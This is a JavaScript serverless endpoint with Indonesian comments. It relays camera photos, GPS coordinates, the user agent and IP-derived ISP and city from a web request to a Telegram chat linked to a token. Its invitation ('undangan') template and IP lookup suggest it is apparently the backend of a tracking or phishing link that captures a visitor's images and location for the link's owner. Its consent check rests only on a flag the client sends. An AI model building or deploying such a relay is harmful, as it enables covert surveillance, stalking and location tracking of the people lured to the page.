import { verifyToken } from './_lib/auth.js';

const MAX_PHOTO_BYTES = 3_500_000; // batas decoded per foto

export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method Not Allowed' });
  }

  const body = req.body || {};
  const {
    token, photos, latitude, longitude,
    userAgent, consent, template, sendInfo,
  } = body;

  if (consent !== true) {
    return res.status(400).json({ error: 'Persetujuan tidak diberikan.' });
  }

  const auth = verifyToken(token);
  if (!auth) {
    return res.status(403).json({ error: 'Token tidak valid atau kedaluwarsa.' });
  }

  const chatId = auth.chatId;
  const botToken = process.env.TELEGRAM_BOT_TOKEN;
  if (!botToken) {
    console.error('TELEGRAM_BOT_TOKEN tidak diset');
    return res.status(500).json({ error: 'Konfigurasi server tidak lengkap.' });
  }

  const results = { photos: [], info: false };

  try {
    // ===== 1. FOTO =====
    if (Array.isArray(photos) && photos.length > 0) {
      for (let i = 0; i < photos.length; i++) {
        const raw = String(photos[i] || '');
        const base64 = raw.replace(/^data:image\/\w+;base64,/, '');

        if (!base64) {
          results.photos.push({ index: i, ok: false, error: 'data kosong' });
          continue;
        }

        const buf = Buffer.from(base64, 'base64');

        if (buf.length < 500) {
          results.photos.push({ index: i, ok: false, error: `terlalu kecil (${buf.length} bytes)` });
          continue;
        }
        if (buf.length > MAX_PHOTO_BYTES) {
          results.photos.push({ index: i, ok: false, error: `terlalu besar (${buf.length} bytes)` });
          continue;
        }

        const form = new FormData();
        form.append('chat_id', String(chatId));
        form.append('photo', new Blob([buf], { type: 'image/jpeg' }), `foto-${Date.now()}-${i + 1}.jpg`);
        form.append('caption', `📸 ${template || 'undangan'} — foto ${i + 1}`);

        let tgRes;
        try {
          tgRes = await fetch(`https://api.telegram.org/bot${botToken}/sendPhoto`, {
            method: 'POST',
            body: form,
          });
        } catch (e) {
          results.photos.push({ index: i, ok: false, error: `network: ${e.message}` });
          continue;
        }

        const tgJson = await tgRes.json().catch(() => ({}));
        if (!tgJson.ok) {
          console.error(`sendPhoto #${i + 1} gagal:`, tgJson);
          results.photos.push({ index: i, ok: false, error: tgJson.description || `HTTP ${tgRes.status}` });
        } else {
          const fileId = tgJson.result?.photo?.slice(-1)?.[0]?.file_id;
          results.photos.push({ index: i, ok: true, file_id: fileId });
        }
      }
    }

    // ===== 2. INFO (lokasi + ISP + UA) =====
    if (sendInfo === true) {
      // 2a. Lokasi
      if (typeof latitude === 'number' && typeof longitude === 'number'
          && Number.isFinite(latitude) && Number.isFinite(longitude)) {
        try {
          const locRes = await fetch(`https://api.telegram.org/bot${botToken}/sendLocation`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: chatId, latitude, longitude }),
          });
          const locJson = await locRes.json().catch(() => ({}));
          if (!locJson.ok) console.error('sendLocation gagal:', locJson);
        } catch (e) {
          console.error('sendLocation network error:', e.message);
        }
      }

      // 2b. ISP dari IP (server-side, tidak bisa dipalsukan browser)
      let isp = 'N/A', ipCity = 'N/A', ipCountry = 'N/A';
      try {
        const fwd = req.headers['x-forwarded-for'] || '';
        const ip = String(fwd).split(',')[0].trim() || req.socket?.remoteAddress || '';
        if (ip && !ip.startsWith('127.') && ip !== '::1') {
          const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp`);
          const d = await r.json();
          if (d.status === 'success') {
            isp = d.isp || 'N/A';
            ipCity = d.city || 'N/A';
            ipCountry = d.country || 'N/A';
          }
        }
      } catch (e) {
        console.error('ip-api gagal:', e.message);
      }

      const rawInfo =
        `📱 Detail Perangkat\n` +
        `Template: ${template || '-'}\n` +
        `User-Agent: ${String(userAgent || '').slice(0, 200)}\n` +
        `ISP: ${isp}\n` +
        `Lokasi IP: ${ipCountry}, ${ipCity}\n` +
        `Waktu: ${new Date().toISOString()}`;

      // Coba Markdown dulu
      let infoOk = false;
      try {
        const infoRes = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ chat_id: chatId, text: rawInfo }),
        });
        const infoJson = await infoRes.json().catch(() => ({}));
        infoOk = infoJson.ok === true;
        if (!infoOk) console.error('sendMessage info gagal:', infoJson);
      } catch (e) {
        console.error('sendMessage network error:', e.message);
      }
      results.info = infoOk;
    }

    const allPhotosOk = results.photos.every(p => p.ok);
    const allOk = allPhotosOk && (sendInfo ? results.info : true);
    const anyOk = results.photos.some(p => p.ok) || results.info;

    if (!allOk) return res.status(207).json({ ok: anyOk, results });
    return res.status(200).json({ ok: true, results });
  } catch (e) {
    console.error('relay error:', e);
    return res.status(500).json({ error: e.message || 'Gagal meneruskan data.' });
  }
}
